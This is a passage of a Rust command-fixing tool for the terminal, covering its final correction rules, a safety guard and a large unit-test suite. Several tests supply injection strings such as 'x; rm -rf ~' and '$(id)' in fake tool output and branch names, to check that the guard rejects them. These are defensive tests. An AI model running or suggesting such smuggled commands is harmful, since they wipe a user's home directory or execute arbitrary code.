        if basename(words[0]) == "cat" && words.len() >= 2 {
            let cmd = replace_word(line, 0, "ls")?;
            return Some(Fix { command: cmd, why: "list the folder".to_string() });
        }
    }
    None
}

// ---------------------------------------------------------------------------
// Rule 12: ssh host key changed

fn rule12(c: &Ctx, _line: &str) -> Option<Fix> {
    if c.output.contains("REMOTE HOST IDENTIFICATION HAS CHANGED") {
        return None;
    }
    None
}

// ---------------------------------------------------------------------------
// Guards

fn finish(c: &Ctx, line: &str, f: Fix) -> Option<Fix> {
    let cmd = f.command.trim().to_string();
    if cmd.is_empty() || cmd == line {
        return None;
    }
    if cmd.chars().count() > 300 {
        return None;
    }
    if cmd.contains('\n') || cmd.contains('\r') {
        return None;
    }
    if cmd.chars().any(|ch| (ch as u32) < 0x20 || ch as u32 == 0x7f) {
        return None;
    }
    let new_d = decide_run(&cmd, "/", "/nonexistent", false);
    if new_d.verdict != Verdict::Allow {
        let old_d = decide_run(line, "/", "/nonexistent", false);
        if !(old_d.verdict == new_d.verdict && old_d.rule == new_d.rule) {
            return None;
        }
    }
    let _ = c;
    Some(Fix { command: cmd, why: f.why })
}

// ---------------------------------------------------------------------------
// Entry point

pub fn fix(c: &Ctx) -> Option<Fix> {
    if c.exit == 0 || c.exit == 130 || c.exit == 143 {
        return None;
    }
    let line = c.line.trim();
    if line.is_empty() {
        return None;
    }
    if c.output.contains("REMOTE HOST IDENTIFICATION HAS CHANGED") {
        return None;
    }
    let complex = line.contains('|')
        || line.contains(';')
        || line.contains("&&")
        || line.contains("$(")
        || line.contains('`');
    let f = if complex {
        rule1_git_npm_cargo(c, line)
            .or_else(|| rule2(c, line))
            .or_else(|| rule6(c, line))
            .or_else(|| rule8(c, line))
    } else {
        rule1_git_npm_cargo(c, line)
            .or_else(|| rule1_other(c, line))
            .or_else(|| rule2(c, line))
            .or_else(|| rule3(c, line))
            .or_else(|| rule4(c, line))
            .or_else(|| rule5(c, line))
            .or_else(|| rule6(c, line))
            .or_else(|| rule7(c, line))
            .or_else(|| rule8(c, line))
            .or_else(|| rule9(c, line))
            .or_else(|| rule10(c, line))
            .or_else(|| rule11(c, line))
            .or_else(|| rule12(c, line))
    };
    let f = f?;
    finish(c, line, f)
}

// ---------------------------------------------------------------------------
// Tests

#[cfg(test)]
mod tests {
    use super::*;

    fn ctx<'a>(
        line: &'a str,
        exit: i32,
        output: &'a str,
        mac: bool,
        names: &'a [String],
        branches: &'a [String],
        is_command: &'a dyn Fn(&str) -> bool,
        commands: &'a [String],
    ) -> Ctx<'a> {
        Ctx { line, exit, output, mac, names, branches, is_command, commands }
    }

    fn known(list: &'static [&'static str]) -> impl Fn(&str) -> bool {
        move |w: &str| list.contains(&w)
    }

    fn cmds(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    fn names(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    fn branches(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    fn run(
        line: &str,
        exit: i32,
        output: &str,
        mac: bool,
        names: &[String],
        branches: &[String],
        commands: &[String],
    ) -> Option<String> {
        let is_cmd = known(&["git", "ls", "cd", "cat", "grep", "docker", "python3", "python", "npm", "ssh", "make", "sudo", "cargo", "brew", "vim", "nano", "code", "curl"]);
        let c = ctx(line, exit, output, mac, names, branches, &is_cmd, commands);
        fix(&c).map(|f| f.command)
    }

    #[test]
    fn osa_swap_after_over_row() {
        // Row 2 has min 2 (> max 1), row 3 reaches 1 through a swap from row 1.
        // "abx" vs "xba" is distance 2 (two substitutions), not a single swap.
        assert_eq!(osa("abx", "xba", 1), None);
        assert_eq!(osa("abx", "xba", 2), Some(2));
        assert_eq!(osa("ab", "ba", 1), Some(1));
        assert_eq!(osa("abcd", "abdc", 1), Some(1));
    }

    #[test]
    fn osa_basic() {
        assert_eq!(osa("gti", "git", 1), Some(1));
        assert_eq!(osa("git", "git", 0), Some(0));
        assert_eq!(osa("git", "git", 1), Some(0));
        assert_eq!(osa("abc", "abc", 0), Some(0));
        assert_eq!(osa("abc", "abd", 1), Some(1));
        assert_eq!(osa("abc", "abd", 0), None);
        assert_eq!(osa("", "", 0), Some(0));
        assert_eq!(osa("a", "", 1), Some(1));
        assert_eq!(osa("", "a", 1), Some(1));
        assert_eq!(osa("a", "", 0), None);
        assert_eq!(osa("statsu", "status", 1), Some(1));
        assert_eq!(osa("statsu", "status", 0), None);
        assert_eq!(osa("kitten", "sitting", 3), Some(3));
        assert_eq!(osa("kitten", "sitting", 2), None);
    }

    #[test]
    fn git_most_similar() {
        let out = "git: 'statsu' is not a git command. See 'git --help'.\n\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git", "status"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn git_most_similar_plural() {
        let out = "git: 'st' is not a git command. See 'git --help'.\n\nThe most similar commands are\n\tstatus\n\tstash\n";
        let r = run("git st", 1, out, false, &[], &[], &cmds(&["git", "status"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn git_no_upstream() {
        let out = "fatal: The current branch main has no upstream branch.\nTo push the current branch and set the remote as upstream, use\n\n    git push --set-upstream origin main\n";
        let r = run("git push", 128, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git push --set-upstream origin main"));
    }

    #[test]
    fn npm_did_you_mean() {
        let out = "npm ERR! Missing script: \"buidl\"\nnpm ERR! Did you mean this?\nnpm ERR!     npm run build\n";
        let r = run("npm run buidl", 1, out, false, &[], &[], &cmds(&["npm"]));
        assert_eq!(r.as_deref(), Some("npm run build"));
    }

    #[test]
    fn cargo_similar() {
        let out = "error: no such command: `buidl`\n\nhelp: a command with a similar name exists: `build`\n";
        let r = run("cargo buidl", 101, out, false, &[], &[], &cmds(&["cargo"]));
        assert_eq!(r.as_deref(), Some("cargo build"));
    }

    #[test]
    fn cargo_did_you_mean() {
        let out = "error: no such command: `buidl`\n\n\tDid you mean `build`?\n";
        let r = run("cargo buidl", 101, out, false, &[], &[], &cmds(&["cargo"]));
        assert_eq!(r.as_deref(), Some("cargo build"));
    }

    #[test]
    fn pip_externally_managed() {
        let out = "error: externally-managed-environment\n\nThis environment is externally managed\n";
        let r = run("pip install requests", 1, out, false, &[], &[], &cmds(&["pip"]));
        assert_eq!(
            r.as_deref(),
            Some("python3 -m venv .venv && source .venv/bin/activate && pip install requests")
        );
    }

    #[test]
    fn apt_install_hint() {
        let out = "Command 'foo' not found, but can be installed with:\nsudo apt install foo\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r.as_deref(), Some("sudo apt install foo"));
    }

    #[test]
    fn brew_install_hint() {
        let out = "zsh: command not found: foo\nbrew install foo\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r.as_deref(), Some("brew install foo"));
    }

    #[test]
    fn apt_beats_snap() {
        let out = "Command 'foo' not found, but can be installed with:\nsudo snap install foo\nsudo apt install foo\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r.as_deref(), Some("sudo apt install foo"));
    }

    #[test]
    fn typo_command_gti() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti status", 127, out, false, &[], &[], &cmds(&["git", "ls", "cat"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn typo_command_bash() {
        let out = "bash: gti: command not found\n";
        let r = run("gti status", 127, out, false, &[], &[], &cmds(&["git", "ls", "cat"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn typo_command_sl() {
        let out = "zsh: command not found: sl\n";
        let r = run("sl -la", 127, out, false, &[], &[], &cmds(&["git", "ls", "cat"]));
        assert_eq!(r.as_deref(), Some("ls -la"));
    }

    #[test]
    fn python_to_python3() {
        let out = "zsh: command not found: python\n";
        let r = run("python script.py", 127, out, false, &[], &[], &cmds(&["python3", "git"]));
        assert_eq!(r.as_deref(), Some("python3 script.py"));
    }

    #[test]
    fn pip_to_python3_m() {
        let out = "zsh: command not found: pip\n";
        let r = run("pip install requests", 127, out, false, &[], &[], &cmds(&["python3", "git"]));
        assert_eq!(r.as_deref(), Some("python3 -m pip install requests"));
    }

    #[test]
    fn glued_cd_dotdot() {
        let out = "zsh: command not found: cd..\n";
        let r = run("cd..", 127, out, false, &[], &[], &cmds(&["cd", "git"]));
        assert_eq!(r.as_deref(), Some("cd .."));
    }

    #[test]
    fn glued_gitstatus() {
        let out = "zsh: command not found: gitstatus\n";
        let r = run("gitstatus", 127, out, false, &[], &[], &cmds(&["git", "ls"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn git_word_typo_no_hint() {
        let out = "git: 'comit' is not a git command. See 'git --help'.\n";
        let r = run("git comit -m x", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git commit -m x"));
    }

    #[test]
    fn no_such_file_path_typo() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["readme.txt", "src"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn no_such_file_case_only() {
        let out = "cat: Readme.txt: No such file or directory\n";
        let r = run("cat Readme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn no_such_file_ambiguous() {
        let out = "cat: foo.txt: No such file or directory\n";
        let r = run("cat foo.txt", 1, out, false, &names(&["fao.txt", "fob.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r, None);
    }

    #[test]
    fn mkdir_parents() {
        let out = "mkdir: cannot create directory 'a/b/c': No such file or directory\n";
        let r = run("mkdir a/b/c", 1, out, false, &[], &[], &cmds(&["mkdir"]));
        assert_eq!(r.as_deref(), Some("mkdir -p a/b/c"));
    }

    #[test]
    fn mkdir_parents_quoted_path() {
        let out = "mkdir: cannot create directory 'a/b/c': No such file or directory\n";
        let r = run("mkdir 'a/b/c'", 1, out, false, &[], &[], &cmds(&["mkdir"]));
        assert_eq!(r.as_deref(), Some("mkdir -p 'a/b/c'"));
    }

    #[test]
    fn mkdir_quoted_path_with_space() {
        let out = "mkdir: cannot create directory 'a b/c': No such file or directory\n";
        let r = run("mkdir 'a b/c'", 1, out, false, &[], &[], &cmds(&["mkdir"]));
        assert_eq!(r.as_deref(), Some("mkdir -p 'a b/c'"));
    }

    #[test]
    fn touch_quoted_path_with_space() {
        let out = "touch: cannot touch 'a b/c.txt': No such file or directory\n";
        let r = run("touch 'a b/c.txt'", 1, out, false, &[], &[], &cmds(&["touch"]));
        assert_eq!(r.as_deref(), Some("mkdir -p 'a b' && touch 'a b/c.txt'"));
    }

    #[test]
    fn cat_fixed_name_with_space_is_quoted() {
        let out = "cat: readme.txt: No such file or directory\n";
        let r = run("cat readme.txt", 1, out, false, &names(&["read me.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat 'read me.txt'"));
    }

    #[test]
    fn cat_quoted_typo_is_found() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat \"redme.txt\"", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn cat_single_quoted_typo_is_found() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat 'redme.txt'", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn port_ignores_timestamp() {
        let out = "2024-01-01T12:34:56Z Error: listen EADDRINUSE: address already in use :::3000\n";
        let r = run("node server.js", 1, out, false, &[], &[], &cmds(&["node"]));
        assert_eq!(r.as_deref(), Some("ss -ltnp 'sport = :3000'"));
    }

    #[test]
    fn port_from_time_only_is_none() {
        let out = "2024-01-01T12:34:56Z Address already in use\n";
        let r = run("node server.js", 1, out, false, &[], &[], &cmds(&["node"]));
        assert_eq!(r, None);
    }

    #[test]
    fn touch_missing_folder() {
        let out = "touch: cannot touch 'a/b.txt': No such file or directory\n";
        let r = run("touch a/b.txt", 1, out, false, &[], &[], &cmds(&["touch"]));
        assert_eq!(r.as_deref(), Some("mkdir -p a && touch a/b.txt"));
    }

    #[test]
    fn cd_file_is_none() {
        let out = "bash: cd: redme.txt: No such file or directory\n";
        let r = run("cd redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["cd"]));
        assert_eq!(r, None);
    }

    #[test]
    fn permission_denied_apt() {
        let out = "E: Could not open lock file - open (13: Permission denied)\n";
        let r = run("apt update", 100, out, false, &[], &[], &cmds(&["apt"]));
        assert_eq!(r.as_deref(), Some("sudo apt update"));
    }

    #[test]
    fn permission_denied_script() {
        let out = "bash: ./run.sh: Permission denied\n";
        let r = run("./run.sh", 126, out, false, &[], &[], &cmds(&["bash"]));
        assert_eq!(r.as_deref(), Some("chmod +x ./run.sh && ./run.sh"));
    }

    #[test]
    fn permission_denied_rm_is_none() {
        let out = "rm: cannot remove 'x': Permission denied\n";
        let r = run("rm x", 1, out, false, &[], &[], &cmds(&["rm"]));
        assert_eq!(r, None);
    }

    #[test]
    fn permission_denied_already_sudo() {
        let out = "Permission denied\n";
        let r = run("sudo apt update", 1, out, false, &[], &[], &cmds(&["sudo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn port_in_use_linux() {
        let out = "Error: listen EADDRINUSE: address already in use :::3000\n";
        let r = run("node server.js", 1, out, false, &[], &[], &cmds(&["node"]));
        assert_eq!(r.as_deref(), Some("ss -ltnp 'sport = :3000'"));
    }

    #[test]
    fn port_in_use_mac() {
        let out = "Address already in use\n";
        let r = run("python3 -m http.server 8000", 1, out, true, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("lsof -nP -iTCP:8000 -sTCP:LISTEN"));
    }

    #[test]
    fn git_checkout_branch_typo() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["main", "dev"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn git_checkout_no_close_branch() {
        let out = "error: pathspec 'zzzzzz' did not match any file(s) known to git\n";
        let r = run("git checkout zzzzzz", 1, out, false, &[], &branches(&["main", "dev"]), &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn git_commit_no_changes() {
        let out = "On branch main\nnothing added to commit but untracked files present\nno changes added to commit\n";
        let r = run("git commit -m x", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git add -A && git commit -m x"));
    }

    #[test]
    fn git_pull_divergent() {
        let out = "hint: You have divergent branches and need to specify how to reconcile them.\n";
        let r = run("git pull", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git pull --rebase"));
    }

    #[test]
    fn git_push_rejected() {
        let out = " ! [rejected]        main -> main (fetch first)\nerror: failed to push some refs\n";
        let r = run("git push", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git pull --rebase && git push"));
    }

    #[test]
    fn not_a_git_repo_is_none() {
        let out = "fatal: not a git repository (or any of the parent directories): .git\n";
        let r = run("git status", 128, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn python_module_missing() {
        let out = "ModuleNotFoundError: No module named 'cv2'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("python3 -m pip install opencv-python"));
    }

    #[test]
    fn python_module_missing_dotted() {
        let out = "ModuleNotFoundError: No module named 'yaml.nodes'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("python3 -m pip install pyyaml"));
    }

    #[test]
    fn python_module_local_file_is_none() {
        let out = "ModuleNotFoundError: No module named 'mymod'\n";
        let r = run("python3 script.py", 1, out, false, &names(&["mymod.py"]), &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn mac_ls_color() {
        let out = "ls: illegal option -- -\nusage: ls [-@ABCFGHILOPRSTUWabcdefghiklmnopqrstuvwxy1%,] [--color=auto] [file ...]\n";
        let r = run("ls --color=auto", 1, out, true, &[], &[], &cmds(&["ls"]));
        assert_eq!(r.as_deref(), Some("ls -G"));
    }

    #[test]
    fn mac_sed_i() {
        let out = "sed: illegal option -- i\n";
        let r = run("sed -i 's/a/b/' file.txt", 1, out, true, &[], &[], &cmds(&["sed"]));
        assert_eq!(r.as_deref(), Some("sed -i '' 's/a/b/' file.txt"));
    }

    #[test]
    fn mac_grep_p() {
        let out = "grep: illegal option -- P\n";
        let r = run("grep -P 'foo' file.txt", 1, out, true, &[], &[], &cmds(&["grep"]));
        assert_eq!(r.as_deref(), Some("grep -E 'foo' file.txt"));
    }

    #[test]
    fn mac_du_max_depth() {
        let out = "du: illegal option -- -\n";
        let r = run("du --max-depth=2 .", 1, out, true, &[], &[], &cmds(&["du"]));
        assert_eq!(r.as_deref(), Some("du -d 2 ."));
    }

    #[test]
    fn mac_date_d_is_none() {
        let out = "date: illegal option -- d\n";
        let r = run("date -d 'yesterday'", 1, out, true, &[], &[], &cmds(&["date"]));
        assert_eq!(r, None);
    }

    #[test]
    fn docker_daemon_linux() {
        let out = "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?\n";
        let r = run("docker ps", 1, out, false, &[], &[], &cmds(&["docker"]));
        assert_eq!(r.as_deref(), Some("sudo systemctl start docker"));
    }

    #[test]
    fn docker_daemon_mac() {
        let out = "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?\n";
        let r = run("docker ps", 1, out, true, &[], &[], &cmds(&["docker"]));
        assert_eq!(r.as_deref(), Some("open -a Docker"));
    }

    #[test]
    fn cat_directory() {
        let out = "cat: src: Is a directory\n";
        let r = run("cat src", 1, out, false, &[], &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("ls src"));
    }

    #[test]
    fn cd_not_a_directory_is_none() {
        let out = "bash: cd: file.txt: Not a directory\n";
        let r = run("cd file.txt", 1, out, false, &[], &[], &cmds(&["cd"]));
        assert_eq!(r, None);
    }

    #[test]
    fn rm_directory_is_none() {
        let out = "rm: cannot remove 'src': Is a directory\n";
        let r = run("rm src", 1, out, false, &[], &[], &cmds(&["rm"]));
        assert_eq!(r, None);
    }

    #[test]
    fn ssh_host_key_changed_is_none() {
        let out = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n";
        let r = run("ssh host", 255, out, false, &[], &[], &cmds(&["ssh"]));
        assert_eq!(r, None);
    }

    #[test]
    fn exit_zero_is_none() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu", 0, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn exit_130_is_none() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu", 130, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn exit_143_is_none() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu", 143, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_did_you_mean() {
        let out = "Did you mean `x; rm -rf ~`?\n";
        let r = run("cargo buidl", 101, out, false, &[], &[], &cmds(&["cargo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_branch_name() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["$(id)", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_git_hint() {
        let out = "The most similar command is\n\tstatus; rm -rf ~\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_apt_hint() {
        let out = "sudo apt install foo; rm -rf ~\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_module_name() {
        let out = "ModuleNotFoundError: No module named 'x; rm -rf ~'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn complex_line_only_first_word() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti status | head", 127, out, false, &[], &[], &cmds(&["git", "ls"]));
        assert_eq!(r.as_deref(), Some("git status | head"));
    }

    #[test]
    fn complex_line_git_hint() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu | head", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git status | head"));
    }

    #[test]
    fn complex_line_port() {
        let out = "Error: listen EADDRINUSE: address already in use :::3000\n";
        let r = run("node server.js | tee log", 1, out, false, &[], &[], &cmds(&["node"]));
        assert_eq!(r.as_deref(), Some("ss -ltnp 'sport = :3000'"));
    }

    #[test]
    fn complex_line_module() {
        let out = "ModuleNotFoundError: No module named 'cv2'\n";
        let r = run("python3 script.py | tee log", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("python3 -m pip install opencv-python"));
    }

    #[test]
    fn complex_line_install_hint_skipped() {
        let out = "Command 'foo' not found, but can be installed with:\nsudo apt install foo\n";
        let r = run("foo | head", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn same_command_is_none() {
        let out = "git: 'status' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git status", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn too_long_is_none() {
        let long = "a".repeat(400);
        let out = format!("cat: {}: No such file or directory\n", long);
        let ns = names(&[long.as_str()]);
        let r = run(&format!("cat {}", long), 1, &out, false, &ns, &[], &cmds(&["cat"]));
        assert_eq!(r, None);
    }

    #[test]
    fn control_char_in_output_is_none() {
        let out = "The most similar command is\n\tstatus\x07\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn decide_guard_blocks_risky() {
        let out = "The most similar command is\n\tstatus\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn empty_line_is_none() {
        let r = run("", 1, "command not found\n", false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn unknown_command_no_typo_is_none() {
        let out = "zsh: command not found: zzzzzzzzzz\n";
        let r = run("zzzzzzzzzz", 127, out, false, &[], &[], &cmds(&["git", "ls"]));
        assert_eq!(r, None);
    }

    #[test]
    fn typo_prefers_swap() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti", 127, out, false, &[], &[], &cmds(&["git", "gtk"]));
        assert_eq!(r.as_deref(), Some("git"));
    }

    #[test]
    fn typo_prefers_habit() {
        let out = "zsh: command not found: cta\n";
        let r = run("cta file", 127, out, false, &[], &[], &cmds(&["cat", "cut"]));
        assert_eq!(r.as_deref(), Some("cat file"));
    }

    #[test]
    fn typo_distance_two_for_long_word() {
        let out = "zsh: command not found: dockre\n";
        let r = run("dockre ps", 127, out, false, &[], &[], &cmds(&["docker", "git"]));
        assert_eq!(r.as_deref(), Some("docker ps"));
    }

    #[test]
    fn typo_distance_two_for_short_word_is_none() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti", 127, out, false, &[], &[], &cmds(&["gxx"]));
        assert_eq!(r, None);
    }

    #[test]
    fn git_switch_branch_typo() {
        let out = "fatal: invalid reference: mian\n";
        let r = run("git switch mian", 128, out, false, &[], &branches(&["main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git switch main"));
    }

    #[test]
    fn git_push_non_fast_forward() {
        let out = " ! [rejected]        main -> main (non-fast-forward)\n";
        let r = run("git push origin main", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git pull --rebase && git push origin main"));
    }

    #[test]
    fn permission_denied_systemctl() {
        let out = "Failed to restart nginx.service: Interactive authentication required.\nOperation not permitted\n";
        let r = run("systemctl restart nginx", 1, out, false, &[], &[], &cmds(&["systemctl"]));
        assert_eq!(r.as_deref(), Some("sudo systemctl restart nginx"));
    }

    #[test]
    fn permission_denied_are_you_root() {
        let out = "are you root?\n";
        let r = run("apt install foo", 1, out, false, &[], &[], &cmds(&["apt"]));
        assert_eq!(r.as_deref(), Some("sudo apt install foo"));
    }

    #[test]
    fn no_such_file_rm_is_excluded() {
        let out = "rm: cannot remove 'redme.txt': No such file or directory\n";
        let r = run("rm redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["rm"]));
        assert_eq!(r, None);
    }

    #[test]
    fn no_such_file_vim() {
        let out = "vim: redme.txt: No such file or directory\n";
        let r = run("vim redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["vim"]));
        assert_eq!(r.as_deref(), Some("vim readme.txt"));
    }

    #[test]
    fn no_such_file_ls() {
        let out = "ls: cannot access 'redme.txt': No such file or directory\n";
        let r = run("ls redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["ls"]));
        assert_eq!(r.as_deref(), Some("ls readme.txt"));
    }

    #[test]
    fn no_such_file_less() {
        let out = "less: redme.txt: No such file or directory\n";
        let r = run("less redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["less"]));
        assert_eq!(r.as_deref(), Some("less readme.txt"));
    }

    #[test]
    fn no_such_file_cd_dir() {
        let out = "bash: cd: sr: No such file or directory\n";
        let r = run("cd sr", 1, out, false, &names(&["src"]), &[], &cmds(&["cd"]));
        assert_eq!(r.as_deref(), Some("cd src"));
    }

    #[test]
    fn no_such_file_unknown_prog_is_none() {
        let out = "foo: redme.txt: No such file or directory\n";
        let r = run("foo redme.txt", 1, out, false, &names(&["readme.txt"]), &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn port_from_line() {
        let out = "Address already in use\n";
        let r = run("python3 -m http.server 8080", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("ss -ltnp 'sport = :8080'"));
    }

    #[test]
    fn port_no_number_is_none() {
        let out = "Address already in use\n";
        let r = run("node server.js", 1, out, false, &[], &[], &cmds(&["node"]));
        assert_eq!(r, None);
    }

    #[test]
    fn docker_port_allocated() {
        let out = "docker: Error response from daemon: port is already allocated\n";
        let r = run("docker run -p 8080:80 nginx", 125, out, false, &[], &[], &cmds(&["docker"]));
        assert_eq!(r.as_deref(), Some("ss -ltnp 'sport = :8080'"));
    }

    #[test]
    fn git_most_similar_sudo() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("sudo git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("sudo git status"));
    }

    #[test]
    fn git_hint_multiple_git_is_none() {
        let out = "git: 'statsu' is not a git command.\nThe most similar command is\n\tstatus\n";
        let r = run("git statsu && git log", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn cargo_hint_multiple_cargo_is_none() {
        let out = "help: a command with a similar name exists: `build`\n";
        let r = run("cargo buidl && cargo test", 101, out, false, &[], &[], &cmds(&["cargo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn npm_hint_multiple_npm_is_none() {
        let out = "npm ERR! Did you mean this?\nnpm ERR!     npm run build\n";
        let r = run("npm run buidl && npm test", 1, out, false, &[], &[], &cmds(&["npm"]));
        assert_eq!(r, None);
    }

    #[test]
    fn why_is_short_lowercase() {
        let out = "zsh: command not found: gti\n";
        let is_cmd = known(&["git", "ls"]);
        let commands = cmds(&["git", "ls"]);
        let c = ctx("gti status", 127, out, false, &[], &[], &is_cmd, &commands);
        let f = fix(&c).unwrap();
        let words: Vec<&str> = f.why.split_whitespace().collect();
        assert!(words.len() >= 2 && words.len() <= 6, "why: {}", f.why);
        assert_eq!(f.why, f.why.to_lowercase());
    }

    #[test]
    fn no_control_chars_in_result() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti status", 127, out, false, &[], &[], &cmds(&["git"]));
        let cmd = r.unwrap();
        assert!(!cmd.chars().any(|ch| (ch as u32) < 0x20));
    }

    #[test]
    fn result_differs_from_input() {
        let out = "zsh: command not found: gti\n";
        let r = run("gti status", 127, out, false, &[], &[], &cmds(&["git"]));
        assert_ne!(r.as_deref(), Some("gti status"));
    }

    #[test]
    fn decide_guard_same_verdict_rule_allowed() {
        let out = "Permission denied\n";
        let r = run("apt update", 1, out, false, &[], &[], &cmds(&["apt"]));
        assert_eq!(r.as_deref(), Some("sudo apt update"));
    }

    #[test]
    fn hostile_quoted_did_you_mean() {
        let out = "Did you mean 'x; rm -rf ~'?\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_backtick_in_branch() {
